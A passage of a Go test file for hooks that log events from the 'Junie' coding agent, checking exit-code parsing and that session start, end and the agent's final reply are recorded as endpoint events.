			case tc.wantCode != "" && fmt.Sprint(code) != tc.wantCode:
				t.Fatalf("command.exit_code = %v, want %s", code, tc.wantCode)
			}
		})
	}
}

func TestJunieExitCodeAcceptsOnlyWholeNumbers(t *testing.T) {
	for value, want := range map[interface{}]bool{1.0: true, 0.0: true, -1.0: true, 1.5: false, "1": false, nil: false} {
		if _, ok := junieExitCode(value); ok != want {
			t.Errorf("junieExitCode(%#v) ok = %v, want %v", value, ok, want)
		}
	}
}

// ---------------------------------------------------------------------------
// Session lifecycle and the final reply
// ---------------------------------------------------------------------------

func TestJunieSessionLifecycleAndFinalReply(t *testing.T) {
	logPath := junieTestSetup(t)

	runHookWithInput(t, runSessionStart, junieEvent("SessionStart", "j-life", map[string]interface{}{"source": "startup"}))
	start := lastEndpointEvent(t, logPath)
	if got := leaf(start, "event", "action"); got != "session.started" {
		t.Fatalf("SessionStart action = %q, want session.started", got)
	}
	raw, _ := start["raw"].(map[string]interface{})
	junie, _ := raw["junie"].(map[string]interface{})
	if got, _ := junie["source"].(string); got != "startup" {
		t.Fatalf("raw.junie.source = %q, want startup", got)
	}

	// Through the emitter runStop calls rather than runStop itself, which ends with os.Exit.
	stopInput := junieEvent("Stop", "j-life", map[string]interface{}{
		"stop_hook_active":       false,
		"last_assistant_message": "Added the endpoint and its test.",
	})
	emitStopAssistantResponse(newHookLogger("stop", juniePlatform, "j-life"), stopInput, "j-life")
	var reply map[string]interface{}
	for _, event := range endpointEvents(t, logPath) {
		if leaf(event, "event", "action") == "agent.message" {
			reply = event
		}
	}
	if reply == nil {
		t.Fatal("Stop recorded no agent.message; Junie sends the turn's final reply as last_assistant_message")
	}
	if got := leaf(reply, "session", "id"); got != "j-life" {
		t.Fatalf("agent.message session.id = %q, want j-life", got)
	}

	runHookWithInput(t, runSessionEnd, junieEvent("SessionEnd", "j-life", map[string]interface{}{"reason": "prompt_input_exit"}))
	if got := leaf(lastEndpointEvent(t, logPath), "event", "action"); got != "session.ended" {
		t.Fatalf("SessionEnd action = %q, want session.ended", got)
	}
}
